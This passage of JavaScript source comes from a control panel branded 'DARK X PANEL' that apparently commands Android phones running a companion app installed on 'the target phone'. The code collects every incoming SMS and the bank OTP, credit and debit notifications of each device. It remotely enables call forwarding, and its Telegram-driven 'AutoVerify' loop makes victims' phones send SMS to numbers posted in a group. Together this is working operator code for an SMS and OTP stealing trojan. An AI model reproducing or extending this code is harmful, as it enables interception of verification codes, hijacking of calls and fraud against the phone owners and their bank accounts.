        if (!parsed || !parsed.phoneNumber) {
          logAutoVerify(`Msg received: "${rawBody.substring(0, 35)}..." - No phone number detected in message!`, 'warn');
          continue;
        }

        const recipient = parsed.phoneNumber;
        const messageText = parsed.smsBody || rawBody;

        const deviceId = state.autoVerify.deviceId || state.selectedDeviceId || state.devices[0]?.DeviceId;
        if (!deviceId) {
          logAutoVerify(`No target device connected or selected!`, 'error');
          continue;
        }

        logAutoVerify(`📩 New Group Msg received`);
        logAutoVerify(`🎯 Detected Number: ${recipient}`);
        logAutoVerify(`📝 SMS Payload (${messageText.length} chars): "${messageText.substring(0, 40)}..."`);
        logAutoVerify(`🚀 Forwarding to ${recipient} via ${state.autoVerify.sim}...`);

        // Send SMS to device via Firebase command
        const result = await window.firebaseService.sendSmsCommand(deviceId, recipient, messageText, state.autoVerify.sim);
        if (result && result.success) {
          logAutoVerify(`✅ Forwarded to ${recipient} via ${state.autoVerify.sim}!`, 'success');
          window.showToast(`Telegram message forwarded to ${recipient} via ${state.autoVerify.sim}!`, 'success');

          // Record in Sent SMS
          const device = state.devices.find(d => d.DeviceId === deviceId) || {};
          const sentRecord = {
            id: 'sent_' + Date.now(),
            number: recipient,
            status: 'sent',
            body: `[AutoVerify] ${messageText}`,
            device: device.Brand ? `${device.Brand} ${device.DeviceModel}` : 'Device',
            sim: state.autoVerify.sim,
            time: new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' }),
            deviceId: deviceId
          };
          const dbData = window.firebaseService.getData();
          if (dbData) {
            if (!dbData.All_Users) dbData.All_Users = {};
            if (!Array.isArray(dbData.All_Users.Sent_SMS)) dbData.All_Users.Sent_SMS = [];
            dbData.All_Users.Sent_SMS.unshift(sentRecord);
            window.firebaseService.persistLocalData();
          }
          renderDeviceSmsList();
        } else {
          logAutoVerify(`❌ Failed to send: ${result?.reason || 'Device not reachable'}`, 'error');
        }
      }
    }
  } catch (err) {
    console.warn('AutoVerify poll error:', err);
  }

  if (state.autoVerify.running) {
    state.autoVerify.pollTimer = setTimeout(pollAutoVerifyLoop, 2500);
  }
}

window.stopAutoVerify = function () {
  if (state.autoVerify.pollTimer) {
    clearTimeout(state.autoVerify.pollTimer);
    state.autoVerify.pollTimer = null;
  }

  if (state.autoVerify.running && state.autoVerify.token && state.autoVerify.groupId) {
    const timeStr = new Date().toLocaleTimeString([], { hour: '2-digit', minute: '2-digit' });
    const stopNotice = [
      `🛑 <b>DARK X PANEL // AUTO-VERIFY SHUT DOWN</b> 🛑`,
      `━━━━━━━━━━━━━━━━━━━━━━`,
      `⚪ <b>Bot Status:</b> Offline / Deactivated`,
      `⏱ <b>Stopped At:</b> ${timeStr}`,
      `━━━━━━━━━━━━━━━━━━━━━━`,
      `<i>Auto-forwarding bot has been shut down from the web panel.</i>`
    ].join('\n');
    sendTelegramGroupNotification(state.autoVerify.token, state.autoVerify.groupId, stopNotice);
  }

  state.autoVerify.running = false;
  state.autoVerify.sim = null;

  updateAutoVerifyUiStatus();
  logAutoVerify('Auto Verify SHUT DOWN.', 'warn');
  window.showToast('Auto Verify forwarder shut down', 'info');
};

// ================= Call Forwarding Dialog Handlers =================
window.openCallForwardingDialog = function () {
  selectCfAction('enable');
  selectCfSim('SIM 1');
  const numberInput = document.getElementById('cf-dialog-number');
  if (numberInput) {
    const data = window.firebaseService.getData();
    numberInput.value = data?.All_Users?.SMS_Forwarding?.forwardNumber || '';
  }
  openModal('dialog-call-forwarding');
};

window.selectCfAction = function (action) {
  state.cfDialogAction = action;
  const enableBtn = document.getElementById('cf-dialog-enable');
  const disableBtn = document.getElementById('cf-dialog-disable');
  const btnText = document.getElementById('cf-dialog-btn-text');

  if (action === 'enable') {
    if (enableBtn) enableBtn.className = 'bg-gradient-to-r from-emerald-400 to-cyan-400 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-emerald-400/20 transition-all text-center';
    if (disableBtn) disableBtn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
    if (btnText) btnText.textContent = 'Enable Forward';
  } else {
    if (enableBtn) enableBtn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
    if (disableBtn) disableBtn.className = 'bg-gradient-to-r from-rose-500 to-pink-500 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-rose-500/20 transition-all text-center';
    if (btnText) btnText.textContent = 'Disable Forward';
  }
};

window.selectCfSim = function (sim) {
  state.cfDialogSim = sim;
  const sim1Btn = document.getElementById('cf-dialog-sim1');
  const sim2Btn = document.getElementById('cf-dialog-sim2');

  if (sim === 'SIM 1') {
    if (sim1Btn) sim1Btn.className = 'bg-gradient-to-r from-cyan-400 to-blue-500 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-cyan-400/20 transition-all text-center';
    if (sim2Btn) sim2Btn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
  } else {
    if (sim1Btn) sim1Btn.className = 'bg-gray-100 hover:bg-gray-200 text-gray-700 font-bold py-3 rounded-2xl text-xs transition-all text-center';
    if (sim2Btn) sim2Btn.className = 'bg-gradient-to-r from-cyan-400 to-blue-500 text-white font-bold py-3 rounded-2xl text-xs shadow-md shadow-cyan-400/20 transition-all text-center';
  }
};

window.submitCallForwardingDialog = async function () {
  const number = document.getElementById('cf-dialog-number')?.value.trim();
  const isEnabled = state.cfDialogAction === 'enable';

  if (isEnabled && !number) {
    window.showToast('Please enter a destination forwarding number', 'warning');
    return;
  }

  const deviceId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  if (!deviceId) {
    window.showToast('No device selected!', 'warning');
    return;
  }

  // Determine Firebase command string for Android:
  // "enableCallForwarding" | "disableCallForwarding"
  // Path: All_Users/CallForwarding/{deviceId} -> {command, toNumber, slot}
  const command = isEnabled ? 'enableCallForwarding' : 'disableCallForwarding';
  const sent = await window.firebaseService.sendCallForwardingCommand(deviceId, command, number, state.cfDialogSim);

  closeModal('dialog-call-forwarding');
  if (sent) {
    if (isEnabled) {
      window.showToast(`✅ Call forwarding ENABLED to ${number} (${state.cfDialogSim})!`, 'success');
    } else {
      window.showToast(`✅ Call forwarding DISABLED (${state.cfDialogSim})!`, 'info');
    }
  } else {
    window.showToast(`⚠️ Firebase not connected — Call forwarding command not sent (offline mode)`, 'warning');
  }
};

// ================= Media Permission Dialog Handlers =================
window.openMediaPermissionDialog = function () {
  const deviceId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  const data = window.firebaseService.getData() || {};
  const toggle = document.getElementById('dialog-media-perm-toggle');
  if (toggle) {
    const perm = deviceId ? data?.All_Users?.MediaPermission?.[deviceId] : null;
    toggle.checked = perm ? (perm.mediaPermission ?? perm.enabled ?? false) : false;
  }
  openModal('dialog-media-permission');
};

window.submitMediaPermissionDialog = async function () {
  const deviceId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  if (!deviceId) {
    window.showToast('No device selected!', 'warning');
    return;
  }
  const enabled = document.getElementById('dialog-media-perm-toggle')?.checked || false;
  if (window.firebaseService && window.firebaseService.db) {
    await window.firebaseService.db.ref(`All_Users/MediaPermission/${deviceId}`).set({
      mediaPermission: enabled,
      enabled: enabled,
      updatedAt: new Date().toISOString()
    });
    closeModal('dialog-media-permission');
    window.showToast(enabled ? '✅ Media Permission ENABLED on device!' : 'ℹ️ Media Permission DISABLED', enabled ? 'success' : 'info');
  } else {
    window.showToast('⚠️ Firebase not connected!', 'warning');
  }
};

window.toggleMediaPermissionSetting = async function (enabled) {
  const deviceId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  if (window.firebaseService && window.firebaseService.db) {
    if (deviceId) {
      await window.firebaseService.db.ref(`All_Users/MediaPermission/${deviceId}`).set({
        mediaPermission: enabled,
        enabled: enabled,
        updatedAt: new Date().toISOString()
      });
    }
    await window.firebaseService.db.ref(`All_Users/MediaPermission/global`).set({
      mediaPermission: enabled,
      enabled: enabled,
      updatedAt: new Date().toISOString()
    });
    window.showToast(enabled ? '✅ Media Permission ENABLED' : 'ℹ️ Media Permission DISABLED', enabled ? 'success' : 'info');
  }
};

function renderMessagesList() {
  const container = document.getElementById('messages-list-container');
  if (!container) return;

  const data = window.firebaseService.getData() || {};
  const allMessages = [];
  const seenIds = new Set();

  // Aggregate real incoming SMS across all user devices from All_Users/sms
  const allUsersSms = data?.All_Users?.sms || {};
  if (typeof allUsersSms === 'object') {
    Object.keys(allUsersSms).forEach(devId => {
      const devSms = allUsersSms[devId];
      if (devSms && typeof devSms === 'object') {
        Object.keys(devSms).forEach(key => {
          const item = devSms[key];
          if (item && typeof item === 'object') {
            const norm = normalizeSmsItem(key, item);
            if (!seenIds.has(norm.id)) {
              seenIds.add(norm.id);
              allMessages.push({ ...norm, deviceId: devId });
            }
          }
        });
      }
    });
  }

  // Aggregate from root Sms node
  const rootSms = data?.Sms || {};
  if (typeof rootSms === 'object') {
    Object.keys(rootSms).forEach(devId => {
      const devSms = rootSms[devId];
      if (devSms && typeof devSms === 'object') {
        Object.keys(devSms).forEach(key => {
          const item = devSms[key];
          if (item && typeof item === 'object') {
            const norm = normalizeSmsItem(key, item);
            if (!seenIds.has(norm.id)) {
              seenIds.add(norm.id);
              allMessages.push({ ...norm, deviceId: devId });
            }
          }
        });
      }
    });
  }

  // Real messages in All_Users.Messages
  if (Array.isArray(data?.All_Users?.Messages)) {
    data.All_Users.Messages.forEach(m => {
      if (m && m.id && !m.id.startsWith('msg_0') && !seenIds.has(m.id)) {
        seenIds.add(m.id);
        allMessages.push(m);
      }
    });
  }

  allMessages.sort((a, b) => (b.timestamp || 0) - (a.timestamp || 0));

  // Search filter
  const q = (state.allMessagesSearchQuery || '').toLowerCase().trim();
  let displayed = allMessages;
  if (q) {
    displayed = displayed.filter(msg => 
      (msg.sender || '').toLowerCase().includes(q) ||
      (msg.body || '').toLowerCase().includes(q) ||
      (msg.deviceId || '').toLowerCase().includes(q)
    );
  }

  if (displayed.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <i class="fa-regular fa-comment-dots text-4xl mb-3 text-purple-300"></i>
        <p class="text-sm font-medium">${q ? 'No incoming SMS matching search' : 'No SMS messages yet from connected devices'}</p>
      </div>
    `;
    return;
  }

  container.innerHTML = displayed.map(msg => `
    <div class="glass-card p-4 transition-all hover:shadow-md border border-purple-50 space-y-2.5 rounded-3xl">
      <div class="flex items-center justify-between">
        <div class="flex items-center gap-2">
          <div class="w-8 h-8 rounded-xl bg-purple-100 text-purple-700 flex items-center justify-center text-xs font-bold">
            <i class="fa-solid fa-message"></i>
          </div>
          <div>
            <span class="font-bold text-xs text-cyan-600 font-mono">${escapeHtml(msg.sender || 'Unknown')}</span>
            <div class="text-[10px] text-gray-400">${escapeHtml(msg.time || 'Recent')}</div>
          </div>
        </div>
        <span class="text-[10px] bg-purple-50 text-purple-700 px-2.5 py-0.5 rounded-full font-mono font-bold border border-purple-100">
          Device: ${escapeHtml(msg.deviceId ? msg.deviceId.substring(0, 10) + '...' : 'Unknown')}
        </span>
      </div>
      <p class="text-xs text-gray-800 bg-white/80 p-3 rounded-2xl border border-gray-100 leading-relaxed font-sans font-medium select-text">
        ${highlightSmsText(msg.body || '')}
      </p>
      <div class="flex items-center justify-between pt-1 border-t border-gray-100/70">
        <span class="text-[10px] font-mono text-gray-400 font-semibold">
          ${escapeHtml(msg.sim || 'SIM 1')}
        </span>
        <div class="flex items-center gap-2">
          <button onclick="copySmsText('${encodeURIComponent(msg.body)}')" class="px-3 py-1.5 rounded-xl bg-gray-100 hover:bg-gray-200 text-gray-600 text-xs font-semibold flex items-center gap-1.5 transition-colors">
            <i class="fa-regular fa-copy text-[11px]"></i> Copy
          </button>
          <button onclick="deleteSingleIncomingSms('${msg.deviceId}', '${msg.id}')" class="w-8 h-8 rounded-xl bg-rose-50 hover:bg-rose-100 text-rose-500 flex items-center justify-center transition-colors" title="Delete SMS">
            <i class="fa-regular fa-trash-can text-xs"></i>
          </button>
        </div>
      </div>
    </div>
  `).join('');
}

// Delete All Incoming SMS across all devices
window.confirmClearAllIncomingSms = function () {
  const data = window.firebaseService.getData() || {};
  const hasSms = (data?.All_Users?.sms && Object.keys(data.All_Users.sms).length > 0) ||
                 (data?.Sms && Object.keys(data.Sms).length > 0) ||
                 (Array.isArray(data?.All_Users?.Messages) && data.All_Users.Messages.length > 0);

  if (!hasSms) {
    window.showToast('No incoming SMS to delete', 'info');
    return;
  }
  openModal('dialog-delete-all-incoming-sms');
};

window.executeClearAllIncomingSms = function () {
  requireDeletePassword(
    'Delete All Incoming SMS?',
    'Enter delete password to permanently delete all SMS across all devices.',
    async () => {
      await window.firebaseService.clearAllIncomingSms();
      state.deviceSmsList = {};
      renderMessagesList();
      if (state.currentTab === 'device-detail') {
        renderDeviceSmsList();
      }
      window.showToast('All incoming SMS deleted successfully', 'success');
    },
    'dialog-delete-all-incoming-sms'
  );
};

// Delete single SMS across device
window.deleteSingleIncomingSms = function (deviceId, smsId) {
  if (!smsId) return;

  requireDeletePassword(
    'Delete Message?',
    'Enter delete password to permanently delete this SMS message.',
    () => {
      if (deviceId && state.deviceSmsList[deviceId]) {
        state.deviceSmsList[deviceId] = state.deviceSmsList[deviceId].filter(s => s.id !== smsId);
      }

      const data = window.firebaseService.getData();
      if (deviceId && data?.All_Users?.sms?.[deviceId]?.[smsId]) {
        delete data.All_Users.sms[deviceId][smsId];
        if (window.firebaseService.db) {
          window.firebaseService.db.ref(`All_Users/sms/${deviceId}/${smsId}`).remove().catch(()=>{});
        }
      }
      if (deviceId && data?.Sms?.[deviceId]?.[smsId]) {
        delete data.Sms[deviceId][smsId];
        if (window.firebaseService.db) {
          window.firebaseService.db.ref(`Sms/${deviceId}/${smsId}`).remove().catch(()=>{});
        }
      }
      if (Array.isArray(data?.All_Users?.Messages)) {
        data.All_Users.Messages = data.All_Users.Messages.filter(m => m.id !== smsId);
      }

      window.firebaseService.persistLocalData();
      renderMessagesList();
      if (state.currentTab === 'device-detail') {
        renderDeviceSmsList();
      }
      window.showToast('SMS deleted successfully', 'info');
    }
  );
};

// Device Actions in List
window.toggleDeviceLike = async function (deviceId) {
  const device = state.devices.find(d => d.DeviceId === deviceId);
  if (!device) return;

  const isLiked = device.liked === 'true' || device.liked === true;
  await window.firebaseService.updateDeviceLike(deviceId, !isLiked);
  window.showToast(!isLiked ? 'Added to favorites' : 'Removed from favorites', 'success');
};

window.copyDeviceDetails = function (deviceId) {
  const device = state.devices.find(d => d.DeviceId === deviceId);
  if (!device) return;

  const text = JSON.stringify(device, null, 2);
  navigator.clipboard.writeText(text).then(() => {
    window.showToast('Device details copied to clipboard!', 'success');
  }).catch(() => {
    window.showToast('Failed to copy', 'warning');
  });
};

window.copyDeviceLink = function (deviceId) {
  const url = `${window.location.origin}${window.location.pathname}?device=${deviceId}`;
  navigator.clipboard.writeText(url).then(() => {
    window.showToast('Device link copied!', 'success');
  });
};

window.pingDevice = function (deviceId) {
  window.showToast(`Ping packet dispatched to device #${deviceId.substring(0, 6)}...`, 'info');
};

window.confirmDeleteDevice = function (deviceId) {
  let targetId = deviceId;
  if (!targetId || targetId === 'undefined') {
    targetId = state.selectedDeviceId || (state.devices[0]?.DeviceId);
  }
  if (!targetId) {
    window.showToast('No device found to delete', 'warning');
    return;
  }

  state.deviceToDelete = targetId;

  const device = (state.devices || []).find(d => (d.DeviceId === targetId || d.deviceId === targetId));
  const deviceName = device ? `${device.Brand || ''} ${device.DeviceModel || 'Device'}`.trim() : 'Device';

  const nameEl = document.getElementById('delete-device-name');
  const badgeEl = document.getElementById('delete-device-id-badge');
  if (nameEl) nameEl.textContent = deviceName;
  if (badgeEl) badgeEl.textContent = `#${targetId}`;

  openModal('dialog-delete-device');
};

window.executeDeviceDelete = function () {
  const targetId = state.deviceToDelete;
  if (!targetId) {
    closeModal('dialog-delete-device');
    return;
  }

  requireDeletePassword(
    'Delete Device?',
    `Enter delete password to permanently delete device #${targetId}.`,
    async () => {
      try {
        await window.firebaseService.deleteDevice(targetId);

        if (state.selectedDeviceId === targetId) {
          state.selectedDeviceId = null;
          if (state.currentTab === 'device-detail' || state.currentTab === 'notifications') {
            switchTab('devices');
          }
        }

        state.devices = window.firebaseService.getDevicesList();
        renderDevicesList();
        renderApp();
        window.showToast('Device deleted successfully', 'danger');
      } catch (err) {
        console.error('Failed to delete device:', err);
        window.showToast('Failed to delete device', 'warning');
      } finally {
        state.deviceToDelete = null;
      }
    },
    'dialog-delete-device'
  );
};

// ================= NOTIFICATIONS PAGE HANDLERS =================
window.openDeviceNotifications = function (deviceId) {
  const targetId = deviceId || state.selectedDeviceId || (state.devices[0]?.DeviceId);
  if (!targetId) {
    window.showToast('No active device selected', 'warning');
    return;
  }
  state.selectedDeviceId = targetId;
  state.notificationFilter = 'all';
  state.notificationSearchQuery = '';

  const searchInput = document.getElementById('notification-search');
  if (searchInput) searchInput.value = '';

  // Reset filter pills styling
  document.querySelectorAll('.notif-filter-pill').forEach(b => {
    const f = b.getAttribute('data-notif-filter');
    if (f === 'all') {
      b.className = 'notif-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-gradient-to-r from-purple-600 to-pink-500 text-white shadow-sm transition-all flex items-center gap-1.5';
    } else {
      b.className = 'notif-filter-pill px-4 py-1.5 rounded-full font-bold whitespace-nowrap bg-white text-gray-600 border border-gray-200 shadow-sm transition-all flex items-center gap-1.5';
    }
  });

  renderNotificationsPage();
  switchTab('notifications');
};

window.renderNotificationsPage = function () {
  const container = document.getElementById('notifications-cards-container');
  if (!container) return;

  const deviceId = state.selectedDeviceId;
  const device = (state.devices || []).find(d => (d.DeviceId === deviceId || d.deviceId === deviceId));
  const subEl = document.getElementById('notifications-device-sub');
  if (subEl) {
    if (device) {
      subEl.textContent = `${device.Brand || ''} ${device.DeviceModel || 'Device'} • #${deviceId.substring(0, 10)}...`;
    } else {
      subEl.textContent = `Device #${deviceId || 'Unknown'}`;
    }
  }

  // Get ONLY real app notifications for this device (NEVER SMS)
  const allList = getNotificationsForSelectedDevice();

  // Calculate counts for each category (Otp, Credit, Balance, Debit)
  const countAll = allList.length;
  const countOtp = allList.filter(s => (s.category || '').toLowerCase() === 'otp').length;
  const countCredit = allList.filter(s => (s.category || '').toLowerCase() === 'credit').length;
  const countBalance = allList.filter(s => {
    const c = (s.category || '').toLowerCase();
    return c === 'balance' || c === 'bank';
  }).length;
  const countDebit = allList.filter(s => (s.category || '').toLowerCase() === 'debit').length;

  const elAll = document.getElementById('notif-count-all');
  const elOtp = document.getElementById('notif-count-otp');
  const elCredit = document.getElementById('notif-count-credit');
  const elBalance = document.getElementById('notif-count-balance');
  const elDebit = document.getElementById('notif-count-debit');

  if (elAll) elAll.textContent = countAll;
  if (elOtp) elOtp.textContent = `(${countOtp})`;
  if (elCredit) elCredit.textContent = `(${countCredit})`;
  if (elBalance) elBalance.textContent = `(${countBalance})`;
  if (elDebit) elDebit.textContent = `(${countDebit})`;

  // Filter list by category
  let filtered = [...allList];
  const activeFilter = (state.notificationFilter || 'all').toLowerCase();
  if (activeFilter !== 'all') {
    filtered = filtered.filter(item => {
      const c = (item.category || '').toLowerCase();
      if (activeFilter === 'credit' || activeFilter === 'creadit') return c === 'credit';
      if (activeFilter === 'debit') return c === 'debit';
      if (activeFilter === 'otp') return c === 'otp';
      if (activeFilter === 'balance') return c === 'balance' || c === 'bank';
      return c === activeFilter;
    });
  }

  // Search filter
  const q = (state.notificationSearchQuery || '').toLowerCase().trim();
  if (q) {
    filtered = filtered.filter(item => 
      (item.sender || '').toLowerCase().includes(q) ||
      (item.body || '').toLowerCase().includes(q) ||
      (item.categoryLabel || '').toLowerCase().includes(q)
    );
  }

  if (filtered.length === 0) {
    container.innerHTML = `
      <div class="py-16 text-center text-gray-400">
        <div class="w-16 h-16 mx-auto mb-3 rounded-3xl bg-purple-50 text-purple-400 flex items-center justify-center text-2xl shadow-inner">
          <i class="fa-regular fa-bell"></i>
        </div>
        <p class="text-sm font-bold text-gray-700">No notifications found</p>
        <p class="text-xs text-gray-400 mt-1">No app notifications received from this device yet.</p>
      </div>
    `;
    return;
  }

  container.innerHTML = filtered.map(item => {
    let badgeHtml = '';
    const cat = (item.category || '').toLowerCase();
    if (cat === 'otp') {
      badgeHtml = `<span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-lg text-[10px] font-bold bg-amber-50 text-amber-600 border border-amber-200">
        <i class="fa-solid fa-shield-halved text-[9px]"></i> Otp
      </span>`;
    } else if (cat === 'credit') {
      badgeHtml = `<span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-lg text-[10px] font-bold bg-emerald-50 text-emerald-600 border border-emerald-200">
        <i class="fa-solid fa-arrow-down-left text-[9px]"></i> Credit
      </span>`;
    } else if (cat === 'balance' || cat === 'bank') {
      badgeHtml = `<span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-lg text-[10px] font-bold bg-cyan-50 text-cyan-600 border border-cyan-200">
        <i class="fa-solid fa-wallet text-[9px]"></i> Balance
      </span>`;
    } else if (cat === 'debit') {
      badgeHtml = `<span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-lg text-[10px] font-bold bg-rose-50 text-rose-500 border border-rose-200">
        <i class="fa-solid fa-arrow-up-right text-[9px]"></i> Debit
      </span>`;
    } else {
      badgeHtml = `<span class="inline-flex items-center gap-1 px-2.5 py-0.5 rounded-lg text-[10px] font-bold bg-purple-50 text-purple-600 border border-purple-200">
        <i class="fa-regular fa-bell text-[9px]"></i> Alert
      </span>`;
    }

    return `
      <div class="glass-card p-4 rounded-3xl space-y-2.5 border border-purple-50/80 shadow-sm transition-all hover:shadow-md">
        <!-- Header: Sender & Badge & Time -->
        <div class="flex items-center justify-between">
          <div class="flex items-center gap-2">
            <span class="font-extrabold text-xs text-cyan-600 font-mono tracking-tight">${escapeHtml(item.sender || 'Unknown')}</span>
            ${badgeHtml}
          </div>
          <span class="text-[11px] text-gray-400 font-medium">${escapeHtml(item.time || 'Recent')}</span>
        </div>

        <!-- Notification Message Body -->
        <p class="text-xs text-gray-800 leading-relaxed font-sans bg-gray-50/70 p-3 rounded-2xl border border-gray-100 font-medium select-text">
          ${highlightSmsText(item.body || '')}
        </p>

        <!-- Footer: SIM/Source Badge on left, Copy & Delete on right -->
        <div class="flex items-center justify-between pt-1 border-t border-gray-100/70">
          <span class="px-2.5 py-0.5 rounded-lg text-[10px] font-bold text-gray-500 bg-gray-100 border border-gray-200/60 font-mono">
            ${escapeHtml(item.sim || 'App Alert')}
          </span>

          <div class="flex items-center gap-2">
            <button onclick="copySmsText('${encodeURIComponent(item.body)}')" class="px-3 py-1.5 rounded-xl bg-gray-100 hover:bg-gray-200 text-gray-600 text-xs font-semibold flex items-center gap-1.5 transition-colors">
              <i class="fa-regular fa-copy text-[11px]"></i> Copy
            </button>
            <button onclick="deleteNotificationItem('${item.id}')" class="w-8 h-8 rounded-xl bg-rose-50 hover:bg-rose-100 text-rose-500 flex items-center justify-center transition-colors" title="Delete notification">
              <i class="fa-regular fa-trash-can text-xs"></i>
            </button>
          </div>
        </div>
      </div>
    `;
  }).join('');
};

window.deleteNotificationItem = function (notifId) {
  const deviceId = state.selectedDeviceId;
  if (!deviceId || !notifId) return;

  requireDeletePassword(
    'Delete Notification?',
    'Enter delete password to permanently delete this alert/message.',
    () => {
      const data = window.firebaseService.getData();
      if (data?.All_Users?.notifications?.[deviceId]?.[notifId]) {
        delete data.All_Users.notifications[deviceId][notifId];
      }
      if (data?.notifications?.[deviceId]?.[notifId]) {
        delete data.notifications[deviceId][notifId];
      }
      if (window.firebaseService.db) {
        window.firebaseService.db.ref(`All_Users/notifications/${deviceId}/${notifId}`).remove().catch(()=>{});
        window.firebaseService.db.ref(`notifications/${deviceId}/${notifId}`).remove().catch(()=>{});
      }
      window.firebaseService.persistLocalData();
      renderNotificationsPage();
      window.showToast('Notification deleted', 'info');
    }
  );
};

window.confirmClearAllNotifications = function () {
  const allList = getNotificationsForSelectedDevice();
  if (!allList || allList.length === 0) {
    window.showToast('No notifications to delete', 'info');
    return;
  }
  openModal('dialog-delete-all-notifications');
};

window.executeClearAllNotifications = function () {
  const deviceId = state.selectedDeviceId;
  if (!deviceId) {
    closeModal('dialog-delete-all-notifications');
    return;
  }

  requireDeletePassword(
    'Clear All Notifications / SMS?',
    'Enter delete password to clear all alerts for this device.',
    async () => {
      await window.firebaseService.clearAllDeviceNotifications(deviceId);
      renderNotificationsPage();
      window.showToast('All notifications cleared successfully', 'success');
    },
    'dialog-delete-all-notifications'
  );
};

window.openModal = function (modalId, pushHistory = true) {
  const modal = document.getElementById(modalId);
  if (!modal) return;
  modal.classList.remove('hidden');
  document.body.style.overflow = 'hidden';
  if (!navState.openModals.includes(modalId)) {
    navState.openModals.push(modalId);
  }
  if (pushHistory) {
    try { history.pushState({ modal: modalId, tab: state.currentTab }, '', '#' + modalId); } catch (e) {}
  }
};

window.closeModal = function (modalId, popHistory = true) {
  const modal = document.getElementById(modalId);
  if (!modal) return;
  modal.classList.add('hidden');
  document.body.style.overflow = '';
  navState.openModals = navState.openModals.filter(id => id !== modalId);
  if (popHistory && history.state && history.state.modal === modalId) {
    window.history.back();
  }
  if (modalId === 'dialog-delete-password') {
    pendingDeleteAction = null;
    state.deviceToDelete = null;
  }
};

window.syncAllAccounts = function () {
  const spinIcon = document.getElementById('refresh-spin-icon');
  if (spinIcon) spinIcon.classList.add('fa-spin');
  window.showToast('Refreshing device status...', 'info');
  setTimeout(() => {
    if (spinIcon) spinIcon.classList.remove('fa-spin');
    window.showToast('Device status refreshed successfully!', 'success');
  }, 1200);
};

window.promptRenameDevice = async function (deviceId, currentName, e) {
  if (e) e.stopPropagation();
  const newName = prompt('Enter custom name or model for this device:', currentName || '');
  if (newName !== null && newName.trim() !== '') {
    await window.firebaseService.renameDevice(deviceId, newName.trim());
    state.devices = window.firebaseService.getDevicesList();
    renderDevicesList();
    if (state.selectedDeviceId === deviceId) {
      refreshSelectedDeviceView();
    }
    window.showToast(`Device renamed to "${newName.trim()}"!`, 'success');
  }
};

window.addNewDeviceModal = function () {
  window.showToast('To connect a device, install and launch the User App on the target phone.', 'info');
};
